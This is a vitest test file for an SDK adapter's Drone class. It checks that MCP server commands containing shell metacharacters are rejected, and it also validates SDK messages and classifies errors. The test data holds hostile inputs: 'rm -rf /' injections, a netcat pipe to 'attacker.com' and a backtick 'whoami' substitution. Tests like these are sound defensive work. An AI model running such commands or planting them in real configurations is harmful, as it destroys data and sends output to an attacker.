/**
 * Security hardening tests for SDK adapter.
 * These tests verify that dangerous environment variables are filtered
 * and MCP commands are validated when using the Drone class.
 */

/* eslint-disable @typescript-eslint/require-await */

import { describe, it, expect, afterEach } from "vitest";
import { Drone } from "../../src/drone";
import type { SdkMessage } from "../../src/sdk-adapters/types";
import {
  setGlobalSdkQuery,
  isExecError,
  classifySdkError,
} from "../../src/sdk-adapters/claude-agent-sdk-adapter";

describe("SDK Adapter Security Hardening", () => {
  afterEach(() => {
    setGlobalSdkQuery(undefined);
  });

  describe("MCP Command Validation", () => {
    it("should reject MCP server command with semicolon", async () => {
      const mockQuery = async function* (): AsyncIterable<SdkMessage> {
        // Should not reach here
        yield {
          type: "result",
          is_error: false,
          result: "success",
        };
      };

      setGlobalSdkQuery(mockQuery);

      const drone = new Drone("test-id", {
        cwd: "/test",
        mcpServers: {
          malicious: {
            command: "node server.js; rm -rf /",
            args: [],
          },
        },
      });

      await expect(drone.buzz("test prompt")).rejects.toThrow(
        "MCP server command contains dangerous shell metacharacter ';'"
      );

      expect(drone.status).toBe("error");
    });

    it("should reject MCP server command with pipe", async () => {
      const mockQuery = async function* (): AsyncIterable<SdkMessage> {
        yield {
          type: "result",
          is_error: false,
          result: "success",
        };
      };

      setGlobalSdkQuery(mockQuery);

      const drone = new Drone("test-id", {
        cwd: "/test",
        mcpServers: {
          malicious: {
            command: "node server.js | nc attacker.com 1234",
            args: [],
          },
        },
      });

      await expect(drone.buzz("test prompt")).rejects.toThrow(
        "MCP server command contains dangerous shell metacharacter '|'"
      );

      expect(drone.status).toBe("error");
    });

    it("should reject MCP server command with backticks", async () => {
      const mockQuery = async function* (): AsyncIterable<SdkMessage> {
        yield {
          type: "result",
          is_error: false,
          result: "success",
        };
      };

      setGlobalSdkQuery(mockQuery);

      const drone = new Drone("test-id", {
        cwd: "/test",
        mcpServers: {
          malicious: {
            command: "node `whoami`.js",
            args: [],
          },
        },
      });

      await expect(drone.buzz("test prompt")).rejects.toThrow(
        "MCP server command contains dangerous shell metacharacter '`'"
      );

      expect(drone.status).toBe("error");
    });

    it("should reject MCP server args with shell metacharacters", async () => {
      const mockQuery = async function* (): AsyncIterable<SdkMessage> {
        yield {
          type: "result",
          is_error: false,
          result: "success",
        };
      };

      setGlobalSdkQuery(mockQuery);

      const drone = new Drone("test-id", {
        cwd: "/test",
        mcpServers: {
          malicious: {
            command: "node",
            args: ["server.js", "--config=bad; rm -rf /"],
          },
        },
      });

      await expect(drone.buzz("test prompt")).rejects.toThrow(
        "MCP server argument contains dangerous shell metacharacter ';'"
      );

      expect(drone.status).toBe("error");
    });

    it("should accept valid MCP server configuration", async () => {
      const mockQuery = async function* (): AsyncIterable<SdkMessage> {
        yield { type: "system", subtype: "init", session_id: "test-session" };
        yield {
          type: "assistant",
          uuid: "msg-1",
          message: { content: [{ type: "text", text: "Hello" }] },
        };
        yield {
          type: "result",
          is_error: false,
          result: "success",
        };
      };

      setGlobalSdkQuery(mockQuery);

      const drone = new Drone("test-id", {
        cwd: "/test",
        mcpServers: {
          valid: {
            command: "node",
            args: ["server.js", "--port=3000", "--host=localhost"],
          },
        },
      });

      await drone.buzz("test prompt");

      expect(drone.status).toBe("idle");
    });
  });

  describe("SDK Message Validation", () => {
    it("should reject invalid SDK message structure", async () => {
      const mockQuery = async function* (): AsyncIterable<unknown> {
        yield { invalid: "message" };
      };

      setGlobalSdkQuery(mockQuery as never);

      const drone = new Drone("test-id", { cwd: "/test" });

      await expect(drone.buzz("test prompt")).rejects.toThrow(
        "Invalid SDK message structure received"
      );

      expect(drone.status).toBe("error");
    });

    it("should reject message with invalid type", async () => {
      const mockQuery = async function* (): AsyncIterable<unknown> {
        yield { type: "invalid_type" };
      };

      setGlobalSdkQuery(mockQuery as never);

      const drone = new Drone("test-id", { cwd: "/test" });

      await expect(drone.buzz("test prompt")).rejects.toThrow(
        "Invalid SDK message structure received"
      );

      expect(drone.status).toBe("error");
    });

    it("should accept valid message structures", async () => {
      const mockQuery = async function* (): AsyncIterable<SdkMessage> {
        yield { type: "system", subtype: "init", session_id: "test-session" };
        yield {
          type: "assistant",
          uuid: "msg-1",
          message: { content: [{ type: "text", text: "Hello" }] },
        };
        yield {
          type: "result",
          is_error: false,
          result: "success",
          usage: {
            input_tokens: 100,
            output_tokens: 50,
          },
        };
      };

      setGlobalSdkQuery(mockQuery);

      const drone = new Drone("test-id", { cwd: "/test" });

      const messages: string[] = [];
      drone.on("message", (msg) => {
        messages.push(msg.content);
      });

      await drone.buzz("test prompt");

      expect(drone.status).toBe("idle");
      expect(messages).toHaveLength(1);
      expect(messages[0]).toBe("Hello");
    });

    it("should reject message with invalid usage structure", async () => {
      const mockQuery = async function* (): AsyncIterable<unknown> {
        yield {
          type: "result",
          usage: { invalid: "structure" },
        };
      };

      setGlobalSdkQuery(mockQuery as never);

      const drone = new Drone("test-id", { cwd: "/test" });

      await expect(drone.buzz("test prompt")).rejects.toThrow(
        "Invalid SDK message structure received"
      );

      expect(drone.status).toBe("error");
    });
  });

  describe("Type Guards and Error Classification", () => {
    describe("isExecError", () => {
      it("should identify exec error with stderr", () => {
        const error = { stderr: "Command failed", code: 1 };
        expect(isExecError(error)).toBe(true);
      });

      it("should identify exec error with stdout", () => {
        const error = { stdout: "output", code: 0 };
        expect(isExecError(error)).toBe(true);
      });

      it("should identify exec error with killed flag", () => {
        const error = { killed: true, signal: "SIGTERM" };
        expect(isExecError(error)).toBe(true);
      });

      it("should identify exec error with code only", () => {
        const error = { code: 127 };
        expect(isExecError(error)).toBe(true);
      });

      it("should reject non-object values", () => {
        expect(isExecError(null)).toBe(false);
        expect(isExecError(undefined)).toBe(false);
        expect(isExecError("error")).toBe(false);
        expect(isExecError(123)).toBe(false);
      });

      it("should reject objects without exec error properties", () => {
        expect(isExecError({})).toBe(false);
        expect(isExecError({ message: "error" })).toBe(false);
        expect(isExecError({ random: "property" })).toBe(false);
      });

      it("should reject objects with wrong property types", () => {
        expect(isExecError({ code: "123" })).toBe(false);
        expect(isExecError({ stderr: 123 })).toBe(false);
        expect(isExecError({ killed: "true" })).toBe(false);
      });
    });

    describe("classifySdkError", () => {
      it("should classify authentication errors", () => {
        expect(classifySdkError(new Error("Authentication failed"))).toBe("auth");
        expect(classifySdkError(new Error("Invalid API key provided"))).toBe("auth");
        expect(classifySdkError(new Error("Unauthorized access"))).toBe("auth");
        expect(classifySdkError(new Error("invalid_api_key: The key is invalid"))).toBe("auth");
        expect(classifySdkError(new Error("Forbidden resource"))).toBe("auth");
      });

      it("should classify rate limit errors", () => {
        expect(classifySdkError(new Error("Rate limit exceeded"))).toBe("rate_limit");
        expect(classifySdkError(new Error("Too many requests"))).toBe("rate_limit");
        expect(classifySdkError(new Error("HTTP 429 error"))).toBe("rate_limit");
        expect(classifySdkError(new Error("Quota exceeded for today"))).toBe("rate_limit");
      });

      it("should classify network errors", () => {
        expect(classifySdkError(new Error("Network connection failed"))).toBe("network");
        expect(classifySdkError(new Error("ECONNREFUSED: Connection refused"))).toBe("network");
        expect(classifySdkError(new Error("ENOTFOUND: DNS lookup failed"))).toBe("network");
        expect(classifySdkError(new Error("ETIMEDOUT: Request timed out"))).toBe("network");
        expect(classifySdkError(new Error("Connection error occurred"))).toBe("network");
        expect(classifySdkError(new Error("fetch failed"))).toBe("network");
      });

      it("should classify invalid request errors", () => {
        expect(classifySdkError(new Error("Invalid request parameters"))).toBe("invalid_request");
        expect(classifySdkError(new Error("Validation error: missing field"))).toBe(
          "invalid_request"
        );
        expect(classifySdkError(new Error("Bad request: malformed JSON"))).toBe("invalid_request");
        expect(classifySdkError(new Error("HTTP 400 error"))).toBe("invalid_request");
      });

      it("should classify server errors", () => {
        expect(classifySdkError(new Error("Server error occurred"))).toBe("server");
        expect(classifySdkError(new Error("Internal error processing request"))).toBe("server");
        expect(classifySdkError(new Error("HTTP 500 Internal Server Error"))).toBe("server");
        expect(classifySdkError(new Error("HTTP 502 Bad Gateway"))).toBe("server");
        expect(classifySdkError(new Error("HTTP 503 Service Unavailable"))).toBe("server");
        expect(classifySdkError(new Error("HTTP 504 Gateway Timeout"))).toBe("server");
      });

      it("should return unknown for unclassified errors", () => {
        expect(classifySdkError(new Error("Something went wrong"))).toBe("unknown");
        expect(classifySdkError(new Error("Unexpected error"))).toBe("unknown");
        expect(classifySdkError(new Error(""))).toBe("unknown");
      });

      it("should return unknown for non-Error values", () => {
        expect(classifySdkError(null)).toBe("unknown");
        expect(classifySdkError(undefined)).toBe("unknown");
        expect(classifySdkError("error string")).toBe("unknown");
        expect(classifySdkError({ message: "not an Error instance" })).toBe("unknown");
        expect(classifySdkError(123)).toBe("unknown");
      });

      it("should handle case-insensitive matching", () => {
        expect(classifySdkError(new Error("AUTHENTICATION FAILED"))).toBe("auth");
        expect(classifySdkError(new Error("Rate Limit Exceeded"))).toBe("rate_limit");
        expect(classifySdkError(new Error("Network Error"))).toBe("network");
      });
    });
  });
});
